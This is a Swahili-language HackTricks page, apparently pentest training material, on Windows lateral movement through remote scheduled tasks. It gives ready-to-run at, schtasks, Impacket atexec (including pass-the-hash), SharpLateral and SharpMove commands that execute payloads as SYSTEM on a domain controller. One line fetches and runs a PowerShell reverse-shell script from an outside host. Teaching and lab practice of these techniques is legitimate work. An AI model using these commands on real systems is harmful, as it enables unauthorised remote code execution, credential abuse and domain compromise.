# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Jinsi inavyofanya kazi

Kwa kuwa na ufikiaji wa kiutawala kwenye seva pangishi ya Windows, mwendeshaji anaweza kuunda na kuanzisha kazi iliyoratibiwa kwa mbali. Chaguo la `/S` huchagua seva pangishi ya mbali, `/U` na `/P` hutoa kitambulisho cha kuunda kazi inapohitajika, na `/RU` huchagua akaunti ambayo kazi itaendeshwa chini yake. Amri inayorejelewa na `/TR` lazima iwepo kwenye mfumo wa mbali.<sup>[[1]](#references)</sup>

Amri ya zamani ya `at` pia inaweza kuratibu amri kwenye seva pangishi ya mbali wakati huduma ya Schedule inaendeshwa. Huendesha kazi zilizoratibiwa chini ya akaunti ya huduma, ambayo kwa kawaida ni `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Unda kazi kisha uiwashe:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Kwa mfano:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Kwa kazi inayojirudia kila wiki, tumia ratiba halali ya kila wiki na ubainishe siku waziwazi:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Kitendo cha kazi kinaweza pia kuwasha PowerShell moja kwa moja. Mfano ufuatao wa maabara hupakua na kuendesha hati; pangisha payload kwenye miundombinu iliyoidhinishwa kwa tathmini pekee:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` ya Impacket huendesha amri za mbali kiotomatiki kupitia huduma ya Task Scheduler na hukubali uthibitishaji kwa nenosiri, heshi ya NTLM, au Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` kupitia SMB

Tekeleza amri kupitia Kipanga Kazi (kwa kutumia _\pipe\atsvc_ kupitia SMB).\
Katika **kali** iko kwenye /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral na SharpMove

SharpLateral hutoa mbinu ya utekelezaji wa kazi iliyoratibiwa:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove hutoa utekelezaji mwingine wa Task Scheduler:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Maelezo zaidi kuhusu [**matumizi ya schtasks pamoja na silver tickets hapa**](../active-directory-methodology/silver-ticket.md#host).

Ondoa kazi za majaribio baada ya kuzitumia:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Microsoft Learn - kuunda schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - amri ya `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
